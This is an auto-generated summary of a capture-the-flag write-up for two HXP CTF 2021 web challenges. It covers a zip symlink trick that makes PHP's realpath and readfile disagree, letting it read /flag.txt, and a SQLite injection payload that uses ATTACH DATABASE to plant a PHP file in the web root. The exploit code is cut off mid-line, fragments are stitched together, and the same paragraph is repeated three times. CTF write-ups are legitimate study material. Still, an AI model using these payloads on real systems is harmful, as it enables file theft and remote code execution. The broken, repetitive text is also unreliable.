# HXP CTF 2021

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-42B6FB2499772D7C`
> Repository: balsn/ctf_writeup
> Original path: 20211217-hxpctf2021/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20211217-hxpctf2021/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** 20211217 Hxpctf 2021
**Difficulty:** 

## Description

Since realpath will not resolve file:// or php://, we can create a zip with this file structure. zip --symlinks -r foo.zip php: Then make realpath and readfile get different file with GET /?file=php://filter/resource=php:/not.txt.

## Concept

Since realpath will not resolve file:// or php://, we can create a zip with this file structure. zip --symlinks -r foo.zip php: Then make realpath and readfile get different file with GET /?file=php://filter/resource=php:/not.txt.

## Objective

Reproduce the documented solution for HXP CTF 2021 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- unzipper
- shitty blog 🤎

## Tools

python, file

## Phases

### analysis: unzipper

Since realpath will not resolve file:// or php://, we can create a zip with this file structure. zip --symlinks -r foo.zip php: Then make realpath and readfile get different file with GET /?file=php://filter/resource=php:/not.txt.

Documented artifact:
$ tree php:
php:
├── filter
│   └── resource=php:
│       └── not.txt
└── not.txt -> /flag.txt

### analysis: shitty blog 🤎

from requests import get, post from requests.utils import unquote as decode from requests.utils import quote as encode from multiprocessing import Pool, Manager from functools import partial target = 'http://localhost:8888' target = 'http://{target_ip}:8888/' sqli_payload = encode("0;ATTACH DATABASE '/var/www/html/data/ginoah.php' AS ginoah;CREATE TABLE ginoah.pwn (dataz text);INSERT INTO ginoah.pwn (dataz) VALUES ('garbage');//") def collision(ses, i): r = get(target) session = decode(r.cooki

**Fallback:** if len(macs) == 0: print('fail finding collision in id, retry again') exit(0) sqli_pool = Pool() sqli_pool.

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20211217-hxpctf2021/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20211217-hxpctf2021/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
